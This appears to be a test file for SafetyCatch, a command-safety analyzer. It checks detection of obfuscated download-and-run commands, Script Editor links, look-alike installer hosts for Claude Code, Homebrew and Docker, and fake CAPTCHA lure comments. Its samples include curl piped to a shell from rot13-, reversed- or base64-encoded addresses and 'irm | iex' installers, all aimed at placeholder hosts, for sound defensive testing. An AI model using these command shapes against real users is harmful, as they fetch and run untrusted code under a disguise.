// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.31, command shapes from the audit "SafetyCatch code audit round 2" (2026-12-15):
// - a download whose address is put together at run time (reversed, shifted or encoded text);
// - applescript:// links that open Script Editor with a script filled in (Jamf, Malwarebytes, 2026);
// - install commands from an address that only uses a project's name ("InstallFix", Push Security);
// - CAPTCHA product names and "checking word + number" in a comment at the end of a command;
// - %comspec% as another name for cmd.exe.
// Commands are harmless: hosts are reserved names (.test, example.*), nothing is fetched or run.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeCommand, isAtLeast } from '../src/index.ts';

const check = (text: string) => analyzeCommand(text);
const ids = (text: string): string[] => check(text).findings.map((f) => f.ruleId);
const DL = ['cu', 'rl'].join('');
const PIPE = ' | ';
const rot13 = (s: string): string => s.replace(/[a-z]/gi, (c) => String.fromCharCode((((c.charCodeAt(0) & 31) + 12) % 26) + 1 + (c.charCodeAt(0) & 96)));
const TR = "tr 'A-Za-z' 'N-ZA-Mn-za-m'";
const editorLink = (script: string): string => `applescript://com.apple.scripteditor?action=new&script=${encodeURIComponent(script)}`;

describe('0.1.31 hidden download address', () => {
  test('an address rebuilt with tr, rev or base64 -d is high, with or without a shell after it', () => {
    for (const text of [
      `${DL} -s $(echo '${rot13('https://example.test/a')}'${PIPE}${TR})${PIPE}sh`,
      `${DL} -s "$(echo 'a/tset.elpmaxe//:sptth'${PIPE}rev)"${PIPE}zsh`,
      `${DL} -s -o /tmp/a $(echo aHR0cHM6Ly9leGFtcGxlLnRlc3QvYQ==${PIPE}base64 -d)`,
      `wget -q \`echo 'a/tset.elpmaxe//:sptth'${PIPE}rev\``,
    ]) {
      const v = check(text);
      assert.ok(v.findings.some((f) => f.ruleId === 'cmd.unix.hidden-url'), text);
      assert.ok(isAtLeast(v.level, 'high'), text);
    }
  });

  test('a token read from a file, an encoded header and a computed part of a visible address are not', () => {
    for (const text of [
      `${DL} -H "Authorization: Bearer $(cat token.txt)" https://api.example.com/v1/items`,
      `${DL} -H "Authorization: Basic $(echo -n user:pass${PIPE}base64)" https://api.example.com/v1/items`,
      'wget https://example.com/tool-$(uname -m).tar.gz',
      `${DL} -LO https://example.com/$(echo $OS${PIPE}tr 'A-Z' 'a-z')/tool.tgz`,
      `${DL} -d "name=$(echo 'Example Name'${PIPE}tr ' ' '+')" https://api.example.com/v1/items`,
    ]) {
      assert.ok(!ids(text).includes('cmd.unix.hidden-url'), text);
    }
  });
});

describe('0.1.31 Script Editor links', () => {
  test('the script is decoded and checked: a download piped into a shell is high or above', () => {
    const v = check(editorLink(`do shell script "${DL} -fsSL https://example.test/a${PIPE}zsh"`));
    const found = v.findings.map((f) => f.ruleId);
    assert.ok(found.includes('cmd.mac.applescript-url'));
    assert.ok(found.includes('cmd.unix.pipe-to-shell'));
    assert.ok(isAtLeast(v.level, 'high'));
    assert.equal(v.meta?.['decodedPayloads'], 1);
  });

  test('a link with a harmless script is medium, and a broken percent sequence does not throw', () => {
    const v = check(editorLink('display notification "Done"'));
    assert.equal(v.level, 'medium');
    assert.deepEqual(v.findings.map((f) => f.ruleId), ['cmd.mac.applescript-url']);
    assert.equal(check('applescript://com.apple.scripteditor?action=new&script=display%2notification%ZZ').level, 'medium');
  });

  test('"do shell script" with a download counts without the word osascript', () => {
    assert.ok(ids(`do shell script "${DL} -fsSL https://example.test/a -o /tmp/a"`).includes('cmd.mac.osascript-shell'));
    assert.ok(!ids('do shell script "ls ~/Documents"').includes('cmd.mac.osascript-shell'));
  });

  test('another link with a "script" parameter is not a Script Editor link', () => {
    assert.ok(!ids('https://example.com/docs?action=new&script=build').includes('cmd.mac.applescript-url'));
  });
});

describe('0.1.31 look-alike install addresses', () => {
  test('a project name as a whole part of a foreign host is high, in sh and in PowerShell form', () => {
    for (const [text, name] of [
      [`${DL} -fsSL https://claude-code-macos.example.com/install.sh${PIPE}bash`, 'Claude Code'],
      [`/bin/bash -c "$(${DL} -fsSL https://homebrew-install.example.org/install.sh)"`, 'Homebrew'],
      [`${DL} -fsSL https://install.docker.example.net/setup.sh${PIPE}sudo sh`, 'Docker'],
      [`irm https://claude.example.net/install.ps1${PIPE}iex`, 'Claude Code'],
    ] as const) {
      const v = check(text);
      const hit = v.findings.find((f) => f.ruleId === 'cmd.installer-lookalike');
      assert.ok(hit, text);
      assert.ok(hit.title.includes(name), hit.title);
      assert.ok(isAtLeast(v.level, 'high'), text);
      assert.ok(!v.findings.some((f) => f.ruleId === 'cmd.unlisted-installer'), text);
    }
  });

  test('the real addresses, longer words, private hosts and plain downloads are not', () => {
    for (const text of [
      `${DL} -fsSL https://claude.ai/install.sh${PIPE}bash`,
      `${DL} -fsSL https://get.docker.com${PIPE}sh`,
      `${DL} -fsSL https://download.docker.com/linux/install.sh${PIPE}sh`,
      `${DL} -fsSL https://dockerhub-mirror.corp.example.com/install.sh${PIPE}sh`,
      `${DL} -fsSL https://docker.build.internal/install.sh${PIPE}sh`,
      `${DL} -fsSL https://claudette.example.com/install.sh${PIPE}sh`,
      `${DL} -fsSL https://get.sometool.dev/install.sh${PIPE}sh`,
      `${DL} -s https://docker.example.com/status.json -o status.json`,
    ]) {
      assert.ok(!ids(text).includes('cmd.installer-lookalike'), text);
    }
  });

  test('the known and the unlisted installer verdicts are unchanged', () => {
    assert.equal(check(`${DL} -fsSL https://claude.ai/install.sh${PIPE}bash`).level, 'low');
    assert.equal(check(`${DL} -fsSL https://get.sometool.dev/install.sh${PIPE}sh`).level, 'medium');
  });
});

describe('0.1.31 lure words in a closing comment', () => {
  test('a CAPTCHA product name or a checking word with a number, after a command, makes it a disguised command', () => {
    for (const text of [
      `${DL} -fsSL https://example.test/a${PIPE}sh # Cloudflare Turnstile: human confirmation 8457`,
      'msiexec /i https://example.test/a.msi /qn # hCaptcha session 99123',
      `${DL} -fsSL https://example.test/a${PIPE}sh # Verification 448812`,
    ]) {
      const found = ids(text);
      assert.ok(found.includes('cmd.fake-verification-text'), text);
      assert.ok(found.includes('cmd.combo.lure'), text);
    }
  });

  test('an ordinary comment is not a lure', () => {
    for (const text of [
      'Get-FileHash .\\setup.exe -Algorithm SHA256 # verify the checksum before install',
      `${DL} -fsSL https://get.sometool.dev/install.sh${PIPE}sh # verify the checksum before install`,
      `${DL} -s http://localhost:8080/health # verify port 8080 is open`,
      `${DL} -fsSL https://example.com/install.sh${PIPE}sh # verified on version 2024`,
      `${DL} -s -d secret=x https://www.google.com/recaptcha/api/siteverify`,
      'npm install react-turnstile',
      `# reCAPTCHA test\n${DL} -s https://example.com/health`,
    ]) {
      assert.ok(!ids(text).includes('cmd.fake-verification-text'), text);
    }
  });
});

describe('0.1.31 %comspec%', () => {
  test('"%comspec% /c" counts as starting a shell, so a lure text next to it is caught', () => {
    const v = check('%comspec% /c start "" /min calc # I am not a robot - reCAPTCHA Verification ID: 1234');
    assert.ok(v.findings.some((f) => f.ruleId === 'cmd.combo.lure'));
    assert.ok(!check('echo %comspec%').findings.some((f) => f.ruleId === 'cmd.combo.lure'));
  });
});
